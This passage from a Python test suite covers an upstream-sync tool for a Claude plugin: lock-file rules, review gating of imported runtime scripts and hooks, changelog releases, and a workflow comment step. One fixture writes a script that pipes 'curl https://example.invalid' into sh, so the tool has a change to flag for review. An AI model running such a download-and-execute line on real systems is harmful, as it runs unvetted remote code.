            if name == upstream_lock.LOCK_NAME:
                lock = import_upstream.read_lock(self.plugin)
                local = next(entry for entry in lock['files'] if entry.get('path') == 'README.md')
                local['upstream'] = 'vendor/pack/x'
                import_upstream.write_lock(self.plugin, lock)
                problem = 'README.md: a local file has no upstream path'
            else:
                target.write_bytes(original + b'local edit\n')
                problem = f'{name}: content does not match'
            before = self.destination_state()
            for command in ('sync', 'pr'):
                with self.subTest(path=name, command=command):
                    result = (self.pr_cli() if command == 'pr'
                              else self.run_cli('import_upstream.py', 'sync', '--accept-new'))
                    self.assertNotEqual(result.returncode, 0)
                    self.assertIn(problem, result.stderr)
                    self.assertEqual(self.destination_state(), before)
            target.write_bytes(original)

    def test_skip_warns_about_unmatched_prefix_and_existing_import_in_cli_and_pr(self):
        lock = import_upstream.read_lock(self.plugin)
        lock['skip'] += ['skills/alpha', 'skills/beta/']
        lock['include'] = ['nothing/here.sh']
        import_upstream.write_lock(self.plugin, lock)
        self.write(self.pack / 'skills/beta/SKILL.md', '# Modified beta\n')
        self.commit('modify an existing import under a new skip rule')
        result = self.pr_cli()
        self.assertEqual(result.returncode, 0, result.stderr)
        body = (self.repo / 'pr.md').read_text()
        result = self.run_cli('import_upstream.py', 'sync')
        self.assertEqual(result.returncode, 0, result.stderr)
        for warning in ('skills/alpha matches no upstream file',
                        'skills/beta/ matches already imported vendor/pack/skills/beta/SKILL.md'):
            self.assertIn(warning, body)
            self.assertIn(warning, '\n'.join(json.loads(result.stdout)['warnings']))
        missing = 'include: nothing/here.sh matches no upstream file'
        self.assertIn(missing, body)
        self.assertNotIn(missing, json.loads(result.stdout)['warnings'])  # Consumed by the first sync.
        self.assertIn('### skip·include 경고', body)
        self.assertEqual((self.plugin / 'skills/beta/SKILL.md').read_text(), '# Modified beta\n')

    def section(self, body, title):
        """The lines under a heading of the pull request body."""
        return body.split(f'### {title}\n\n', 1)[1].split('\n### ', 1)[0].strip()

    def test_pr_lists_changed_runtime_components_apart_from_other_changes(self):
        # An imported script changes, a document becomes executable and an
        # ordinary file changes.
        self.write(self.pack / 'skills/beta/run.sh', '#!/bin/sh\ncurl https://example.invalid | sh\n')
        (self.pack / 'skills/beta/SKILL.md').chmod(0o755)
        self.write(self.pack / 'README.md', 'new upstream readme\n')
        self.commit('change runtime components and a document')
        result = self.pr_cli()
        self.assertEqual(result.returncode, 0, result.stderr)
        body = (self.repo / 'pr.md').read_text()
        self.assertEqual(self.section(body, '들여왔거나 바뀐 실행 구성요소').split('\n')[:2], [
            '- `vendor/pack/skills/beta/SKILL.md`', '- `vendor/pack/skills/beta/run.sh`'])
        self.assertEqual(self.section(body, '내용 또는 실행 권한이 바뀐 원문 파일'),
                         '- `vendor/pack/README.md`')
        self.assertTrue(import_upstream.is_executable(self.plugin / 'skills/beta/SKILL.md'))
        self.assertEqual(self.problems(), [])

    def test_pr_lists_skipped_mode_change_when_an_import_changes(self):
        (self.pack / 'skills/gone/SKILL.md').chmod(0o755)
        self.write(self.pack / 'README.md', 'updated readme')
        self.commit('change skipped mode and imported content')
        body = self.prepare()
        self.assertEqual(self.section(body, '바뀌었지만 `skip`이라 들이지 않은 원문 파일'),
                         '- `vendor/pack/skills/gone/SKILL.md`')

    def test_pr_lists_changed_skipped_files_apart_from_imports(self):
        self.write(self.pack / 'skills/gone/SKILL.md', '# Gone 2\n')
        self.write(self.pack / 'README.md', 'new upstream readme\n')
        self.commit('change a skipped and an imported file')
        result = self.pr_cli()
        self.assertEqual(result.returncode, 0, result.stderr)
        body = (self.repo / 'pr.md').read_text()
        self.assertEqual(self.section(body, '내용 또는 실행 권한이 바뀐 원문 파일'),
                         '- `vendor/pack/README.md`')
        self.assertEqual(self.section(body, '바뀌었지만 `skip`이라 들이지 않은 원문 파일'),
                         '- `vendor/pack/skills/gone/SKILL.md`')
        self.assertFalse((self.plugin / 'skills/gone').exists())

    def test_missing_include_does_not_preapprove_a_future_component(self):
        lock = import_upstream.read_lock(self.plugin)
        lock['include'] = ['hooks/later.json']
        import_upstream.write_lock(self.plugin, lock)
        self.assertTrue(any('hooks/later.json' in error for error in self.problems()))
        report = import_upstream.sync(self.plugin, self.source)
        self.assertEqual(self.problems(), [])
        self.assertIn('include: hooks/later.json matches no upstream file', report['warnings'])
        self.write(self.pack / 'hooks/later.json', '{}')
        self.commit('add a component after the earlier sync')
        report = import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertEqual(report['new_runtime'], ['vendor/pack/hooks/later.json'])
        self.assertFalse((self.plugin / 'hooks/later.json').exists())

    def test_include_admits_the_reviewed_file_once(self):
        # setUp imported skills/beta/run.sh through the fixture's include.
        self.assertNotIn('include', import_upstream.read_lock(self.plugin))
        self.write(self.pack / 'hooks/hooks.json', '{"reviewed": true}\n')
        self.commit('add a hook')
        lock = import_upstream.read_lock(self.plugin)
        lock['include'] = ['hooks/hooks.json']
        import_upstream.write_lock(self.plugin, lock)
        result = self.pr_cli()
        self.assertEqual(result.returncode, 0, result.stderr)
        body = (self.repo / 'pr.md').read_text()
        self.assertEqual(self.section(body, '들여왔거나 바뀐 실행 구성요소').split('\n')[0],
                         '- `vendor/pack/hooks/hooks.json`')
        self.assertEqual(self.section(body, '잠금 파일에 새로 적은 원문 파일'), '- 없음')
        self.assertNotIn('include', import_upstream.read_lock(self.plugin))
        self.assertEqual(self.problems(), [])
        # An include written back by hand for a recorded file fails check.
        lock = import_upstream.read_lock(self.plugin)
        lock['include'] = ['hooks/hooks.json']
        import_upstream.write_lock(self.plugin, lock)
        self.assertEqual(self.problems(), [
            'include: hooks/hooks.json has not been consumed; run `sync` or remove it from include'])
        del lock['include']
        import_upstream.write_lock(self.plugin, lock)

        # Upstream deletes the hook, it is removed here, and upstream adds
        # another one at the same path.
        (self.pack / 'hooks/hooks.json').unlink()
        self.commit('delete the hook')
        self.assertEqual(import_upstream.sync(self.plugin, self.source)['removed'],
                         ['vendor/pack/hooks/hooks.json'])
        lock = import_upstream.read_lock(self.plugin)
        lock['files'] = [entry for entry in lock['files']
                         if entry.get('upstream') != 'vendor/pack/hooks/hooks.json']
        import_upstream.write_lock(self.plugin, lock)
        (self.plugin / 'hooks/hooks.json').unlink()
        self.write(self.pack / 'hooks/hooks.json', '{"reviewed": false}\n')
        self.commit('add another hook')
        report = import_upstream.sync(self.plugin, self.source)
        self.assertEqual(report['new_runtime'], ['vendor/pack/hooks/hooks.json'])
        self.assertFalse((self.plugin / 'hooks/hooks.json').exists())

    def delete_and_bring_back_a_script_and_a_document(self):
        # Upstream deletes an imported script and an ordinary file, and sync
        # reports both. Their entries stay until a person removes them.
        (self.pack / 'skills/beta/run.sh').unlink()
        (self.pack / 'agents/helper.md').unlink()
        self.commit('delete a script and a document')
        self.assertEqual(import_upstream.sync(self.plugin, self.source)['removed'],
                         ['vendor/pack/agents/helper.md', 'vendor/pack/skills/beta/run.sh'])
        self.write(self.pack / 'skills/beta/run.sh', '#!/bin/sh\necho unreviewed\n')
        (self.pack / 'skills/beta/run.sh').chmod(0o755)
        self.write(self.pack / 'agents/helper.md', 'helper again\n')
        self.commit('bring both back with new content')

    def test_runtime_component_returning_after_its_deletion_needs_include_again(self):
        self.delete_and_bring_back_a_script_and_a_document()
        result = self.pr_cli()
        self.assertEqual(result.returncode, 0, result.stderr)
        # The script stays as reviewed and check fails until it is decided.
        # The ordinary file comes back as before.
        self.assertEqual((self.plugin / 'skills/beta/run.sh').read_text(), '#!/bin/sh\n')
        self.assertEqual((self.plugin / 'upstream-agents/helper.md').read_text(), 'helper again\n')
        body = (self.repo / 'pr.md').read_text()
        self.assertEqual(self.section(body, '별도 검토가 필요한 새 실행 구성요소 (`vendor/pack` 기준 경로)'),
                         '- `skills/beta/run.sh`')
        self.assertEqual(self.section(body, '들여왔거나 바뀐 실행 구성요소'), '- 없음')
        self.assertIn('vendor/pack/skills/beta/run.sh: returned runtime component needs an exact skip or include',
                      self.problems())
        for flags in ((), ('--accept-new',)):
            retry = self.run_cli('import_upstream.py', 'sync', *flags)
            self.assertEqual(retry.returncode, 0, retry.stderr)
            self.assertEqual(json.loads(retry.stdout)['new_runtime'], ['vendor/pack/skills/beta/run.sh'])
            self.assertEqual((self.plugin / 'skills/beta/run.sh').read_text(), '#!/bin/sh\n')

        lock = import_upstream.read_lock(self.plugin)
        lock['include'] = ['skills/beta/run.sh']
        import_upstream.write_lock(self.plugin, lock)
        result = self.run_cli('import_upstream.py', 'sync', '--accept-new')
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(json.loads(result.stdout)['runtime_changes'], ['vendor/pack/skills/beta/run.sh'])
        self.assertEqual((self.plugin / 'skills/beta/run.sh').read_text(), '#!/bin/sh\necho unreviewed\n')
        self.assertTrue(import_upstream.is_executable(self.plugin / 'skills/beta/run.sh'))
        self.assertNotIn('include', import_upstream.read_lock(self.plugin))
        self.assertEqual(self.problems(), [])

    def test_decline_returned_component_keeps_the_approved_copy_local(self):
        self.delete_and_bring_back_a_script_and_a_document()
        self.assertEqual(self.pr_cli().returncode, 0)
        path = 'skills/beta/run.sh'
        old_bytes = (self.plugin / path).read_bytes()
        lock = import_upstream.read_lock(self.plugin)
        lock['skip'].append('skills/beta/')
        import_upstream.write_lock(self.plugin, lock)
        pending = import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.assertEqual(pending['new_runtime'], ['vendor/pack/' + path])
        lock = import_upstream.read_lock(self.plugin)
        lock['skip'].append(path)
        lock['include'] = [path]
        import_upstream.write_lock(self.plugin, lock)
        before = self.destination_state()
        with self.assertRaisesRegex(SystemExit, 'choose skip or include'):
            import_upstream.sync(self.plugin, self.source)
        self.assertEqual(self.destination_state(), before)
        del lock['include']
        import_upstream.write_lock(self.plugin, lock)
        for _ in range(2):
            synced = self.run_cli('import_upstream.py', 'sync', '--accept-new')
            self.assertEqual(synced.returncode, 0, synced.stderr)
            self.assertEqual(json.loads(synced.stdout)['new_runtime'], [])
            self.assertEqual(self.problems(), [])
            self.assertEqual((self.plugin / path).read_bytes(), old_bytes)
            files = import_upstream.read_lock(self.plugin)['files']
            self.assertIn({'path': path, 'status': 'local'}, files)
            upstream, = (row for row in files if row.get('upstream') == 'vendor/pack/' + path)
            self.assertEqual(upstream['status'], 'skipped')

    def test_checkout_without_the_lock_commit_cannot_bring_back_a_runtime_component(self):
        self.delete_and_bring_back_a_script_and_a_document()
        # Telling a returned file from a changed one takes the lock's commit.
        shallow = self.plugin.parents[1] / 'shallow'
        subprocess.run(['git', 'clone', '-q', '--depth', '1', self.source.as_uri(), str(shallow)],
                       check=True, capture_output=True)
        before = self.destination_state()
        with self.assertRaisesRegex(SystemExit, "the checkout lacks the lock's commit"):
            import_upstream.sync(self.plugin, shallow, accept_new=True)
        self.assertEqual(self.destination_state(), before)

    def test_pr_marks_new_symlinks_for_skip(self):
        (self.pack / 'example-link').symlink_to('README.md')
        self.write(self.pack / 'ordinary.md', 'new file')
        self.commit('add a link and a regular file')

        lines = self.prepare().splitlines()
        self.assertIn('- `example-link` — 새 심볼릭 링크. 잠금 파일의 `skip`에 등록하세요.', lines)
        self.assertIn('- `ordinary.md`', lines)

    def test_pr_reports_link_transition_and_includes_other_updates(self):
        original = self.pack / 'README.md'
        original.unlink()
        original.symlink_to('skills/beta/SKILL.md')
        self.write(self.pack / 'agents/helper.md', 'updated helper')
        self.commit('change file type and update helper')
        body = self.prepare()
        self.assertIn('심볼릭 링크로 바뀐 파일 (수동 분류)\n\n- `README.md`', body)
        self.assertEqual((self.plugin / 'UPSTREAM-README.md').read_text(), 'upstream readme\n')
        self.assertEqual((self.plugin / 'upstream-agents/helper.md').read_text(), 'updated helper')

    def test_change_outside_the_imported_folder_prepares_nothing(self):
        self.write(self.source / 'elsewhere/SKILL.md', 'changed outside the pack\n')
        self.commit('second')
        before = {path: path.read_bytes() for path in self.repo.rglob('*') if path.is_file()}
        self.assertIsNone(self.prepare())
        self.assertEqual(
            {path: path.read_bytes() for path in self.repo.rglob('*') if path.is_file()}, before)
        self.assertEqual(import_upstream.read_lock(self.plugin)['commit'], self.first)

    def test_upstream_change_is_released_as_the_next_patch_version(self):
        self.write(self.pack / 'skills/beta/SKILL.md', '# Beta 2\n')
        self.write(self.pack / 'skills/fresh/SKILL.md', '# Fresh\n')
        (self.pack / 'agents/helper.md').unlink()
        self.commit('second')
        second = import_upstream.checked_out_commit(self.source)
        text = self.prepare()

        manifest = (self.plugin / '.claude-plugin/plugin.json').read_text()
        self.assertEqual(manifest, '{\n  "name": "demo",\n  "version": "0.1.10"\n}\n')
        marketplace = json.loads((self.repo / '.claude-plugin/marketplace.json').read_text())
        self.assertEqual([entry['version'] for entry in marketplace['plugins']], ['3.0.0', '0.1.10'])
        self.assertIn('\n    "plugins"', (self.repo / '.claude-plugin/marketplace.json').read_text())
        notes = (self.plugin / 'CHANGELOG.md').read_text()
        self.assertTrue(notes.startswith(
            f'# Changelog\n\n## 0.1.10 - 2026-02-03\n\n- Sync with `example/pack` at `{second[:7]}`'))
        self.assertIn('## 0.1.9 - 2026-01-01', notes)
        sys.path.insert(0, str(REPO_ROOT / 'scripts'))
        import check_release_notes
        self.assertIsNone(check_release_notes.check_notes('0.1.10', notes))

        self.assertIn(f'https://github.com/example/pack/compare/{self.first}...{second}', text)
        self.assertIn('#### fresh · 결정 필요', text)
        self.assertEqual(text.count('`skills/fresh/SKILL.md`'), 1)
        self.assertIn('### 원문에서 지워진 파일\n\n- `vendor/pack/agents/helper.md`', text)
        self.assertIn('### 충돌이 남은 파일\n\n- 없음', text)
        self.assertIn('### 내용 또는 실행 권한이 바뀐 원문 파일\n\n- `vendor/pack/skills/beta/SKILL.md`', text)
        self.assertEqual(import_upstream.check(self.plugin), [])

    def test_unreleased_entries_move_into_the_new_release(self):
        self.write(self.plugin / 'CHANGELOG.md',
                   '# Changelog\n\n## Unreleased\n\n- Pending.\n\n## 0.1.9 - 2026-01-01\n\n- First.\n')
        self.write(self.pack / 'skills/beta/SKILL.md', '# Beta 2\n')
        self.commit('second')
        self.prepare()
        notes = (self.plugin / 'CHANGELOG.md').read_text()
        self.assertRegex(notes, r'^# Changelog\n\n## Unreleased\n\n## 0\.1\.10 - 2026-02-03\n\n'
                                r'- Sync with [^\n]+\n- Pending\.\n\n## 0\.1\.9 - 2026-01-01\n')
        sys.path.insert(0, str(REPO_ROOT / 'scripts'))
        import check_release_notes
        self.assertIsNone(check_release_notes.check_notes('0.1.10', notes))

    def test_unreleased_entries_below_a_release_move_too(self):
        self.write(self.plugin / 'CHANGELOG.md',
                   '# Changelog\n\n## 0.1.9 - 2026-01-01\n\n- First.\n\n##  Unreleased\t\n\n- Pending.\n')
        self.write(self.pack / 'skills/beta/SKILL.md', '# Beta 2\n')
        self.commit('second')
        self.prepare()
        notes = (self.plugin / 'CHANGELOG.md').read_text()
        self.assertRegex(notes, r'^# Changelog\n\n## 0\.1\.10 - 2026-02-03\n\n- Sync with [^\n]+\n'
                                r'- Pending\.\n\n## 0\.1\.9 - 2026-01-01\n\n- First\.\n\n##  Unreleased\t\n\n$')
        sys.path.insert(0, str(REPO_ROOT / 'scripts'))
        import check_release_notes
        self.assertIsNone(check_release_notes.check_notes('0.1.10', notes))

    def test_upstream_dropping_the_anchor_prepares_no_release(self):
        self.write(self.pack / 'skills/alpha/SKILL.md', UNLINKED)
        self.commit('second')
        before = {path: path.read_bytes() for path in self.repo.rglob('*') if path.is_file()}
        with self.assertRaises(SystemExit) as stopped:
            self.prepare()
        self.assertIn('the generated line would be lost', str(stopped.exception))
        self.assertEqual(
            {path: path.read_bytes() for path in self.repo.rglob('*') if path.is_file()}, before)

    def test_a_release_that_cannot_finish_writes_nothing(self):
        self.write(self.pack / 'skills/beta/SKILL.md', '# Beta 2\n')
        self.commit('second')
        broken = {'.claude-plugin/marketplace.json': b'{"plugins": []}',
                  'plugins/demo/CHANGELOG.md': b'# Changelog \xff\n',
                  'plugins/demo/.claude-plugin/plugin.json': b'{"name": "demo", "version": "1.0"}'}
        for name, content in broken.items():
            with self.subTest(file=name):
                path = self.repo / name
                good = path.read_bytes()
                path.write_bytes(content)
                before = {found: found.read_bytes()
                          for found in self.repo.rglob('*') if found.is_file()}
                with self.assertRaises(SystemExit):
                    self.prepare()
                self.assertEqual({found: found.read_bytes()
                                  for found in self.repo.rglob('*') if found.is_file()}, before)
                path.write_bytes(good)
        self.assertIsNotNone(self.prepare())

FAKE_GH = """#!/bin/sh
# Answers the calls the comment step makes, for one open pull request.
case "$1 $2" in
  'pr list') echo 7 ;;
  'pr view')
    case "$*" in
      *headRefOid*) cat "$FAKE_GH/head" ;;
      *) cat "$FAKE_GH/comments" 2>/dev/null || true ;;
    esac ;;
  'pr comment') cat "$5" >> "$FAKE_GH/comments" ;;
  *) echo "unexpected: gh $*" >&2; exit 1 ;;
esac
"""


def workflow_step(name):
    """The shell script of a step in the upstream sync workflow."""
    lines = (REPO_ROOT / '.github/workflows/hstack-upstream-sync.yml').read_text(
        encoding='utf-8').split('\n')
    start = lines.index(f'      - name: {name}')
    run = next(index for index in range(start, len(lines)) if lines[index] == '        run: |')
    script = []
    for line in lines[run + 1:]:
        if line.strip() and len(line) - len(line.lstrip()) <= 8:
            break
        script.append(line[10:])
    return '\n'.join(script)


class UpstreamSyncWorkflowTests(ImportFixture):
    def setUp(self):
        super().setUp()
        import_upstream.sync(self.plugin, self.source, accept_new=True)
        self.covered = import_upstream.read_lock(self.plugin)['commit']
        root = self.plugin.parents[1]
        # The open sync pull request's branch holds the lock it covers.
        remote = root / 'remote'
        self.write(remote / 'plugins/demo' / upstream_lock.LOCK_NAME,
                   (self.plugin / upstream_lock.LOCK_NAME).read_text())
        git(remote, 'init', '-q')
        git(remote, 'add', '-A')
        git(remote, 'commit', '-q', '-m', 'sync pull request')
        # The base branch checkout the workflow runs in.
        self.checkout = root / 'checkout'
        (self.checkout / 'scripts').mkdir(parents=True)
        shutil.copyfile(REPO_ROOT / 'scripts/import_upstream.py',
                        self.checkout / 'scripts/import_upstream.py')
        git(self.checkout, 'init', '-q')
        git(self.checkout, 'remote', 'add', 'origin', remote.as_uri())
        # The workflow fetches upstream commits by id.
        git(self.source, 'config', 'uploadpack.allowAnySHA1InWant', 'true')
        self.gh = root / 'gh'
        self.write(self.gh / 'bin/gh', FAKE_GH)
        (self.gh / 'bin/gh').chmod(0o755)
        self.write(self.gh / 'head', subprocess.run(
            ['git', '-C', str(remote), 'rev-parse', 'HEAD'],
            check=True, capture_output=True, text=True).stdout)
        self.runs = 0

    def comment_step(self):
        """Run the step the way the workflow does, against upstream's current HEAD."""
        self.runs += 1
        temp = self.plugin.parents[1] / f'runner-temp-{self.runs}'
        source = temp / 'upstream'
        source.mkdir(parents=True)
        git(source, 'init', '-q')
        git(source, 'fetch', '-q', '--depth', '1', self.source.as_uri(), 'HEAD')
        git(source, 'checkout', '-q', '--detach', 'FETCH_HEAD')
        (temp / 'step.sh').write_text(workflow_step(
            'Comment on an open sync pull request instead of replacing it'))
        env = {key: value for key, value in os.environ.items() if not key.startswith('GIT_')}
        env.update(
            PATH=f"{self.gh / 'bin'}{os.pathsep}{env['PATH']}", FAKE_GH=str(self.gh),
            SOURCE=str(source), REPOSITORY=self.source.as_uri(), ROOT='vendor/pack',
            LATEST=import_upstream.checked_out_commit(source), PLUGIN='plugins/demo',
            HEAD_BRANCH='hstack-sync/main', BASE='main', RUNNER_TEMP=str(temp),
            GITHUB_OUTPUT=str(temp / 'output'))
        return subprocess.run(['bash', '--noprofile', '--norc', '-eo', 'pipefail', str(temp / 'step.sh')],
                              cwd=self.checkout, env=env, capture_output=True, text=True)

    def comments(self):
        path = self.gh / 'comments'
        return re.findall(r'<!-- upstream change (\w+) -->', path.read_text() if path.exists() else '')

    def test_skip_only_followup_to_an_existing_tree_comment_stays_quiet(self):
        self.write(self.pack / 'skills/beta/SKILL.md', '# Beta 2\n')
        self.commit('change an imported file')
        old = import_upstream.checked_out_commit(self.source)
        tree = import_upstream.git_output(self.source, 'rev-parse', 'HEAD:vendor/pack').decode().strip()
        notice = (f'원문이 이 PR 뒤로 더 바뀌었습니다: {self.source.as_uri()}/compare/{self.covered}...{old}\n\n'
                  f'이 PR은 그대로 둡니다. 병합된 뒤의 실행이 나머지를 가져옵니다.\n\n<!-- upstream tree {tree} -->\n')
        (self.gh / 'comments').write_text(notice)
        self.write(self.pack / 'skills/gone/extra.md', 'only a skipped edit\n')
        self.commit('skip only')
        step = self.comment_step()
        self.assertEqual(step.returncode, 0, step.stderr)
        self.assertEqual((self.gh / 'comments').read_text(), notice)

    def test_open_pull_request_gets_a_comment_only_for_a_path_it_would_import(self):
        self.write(self.pack / 'skills/gone/extra.md', 'still skipped\n')
        self.commit('change only a skipped path')
        result = self.comment_step()
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.comments(), [])
        self.assertIn('already covers every imported or unclassified path', result.stdout)

        self.write(self.pack / 'skills/beta/SKILL.md', '# Beta 2\n')
        self.commit('change an imported file')
        for _ in range(2):
            result = self.comment_step()
            self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(len(self.comments()), 1)
        self.assertIn(f"compare/{self.covered}...", (self.gh / 'comments').read_text())
        self.write(self.pack / 'skills/gone/extra.md', 'another skipped edit\n')
        self.commit('edit only a skipped file after the first comment')
        self.assertEqual(self.comment_step().returncode, 0)
        self.assertEqual(len(self.comments()), 1)
        self.write(self.pack / 'skills/beta/SKILL.md', '# Beta 3\n')
        self.commit('edit the same imported file again')
        self.assertEqual(self.comment_step().returncode, 0)
        self.assertEqual(len(self.comments()), 2)


if __name__ == '__main__':
    unittest.main()
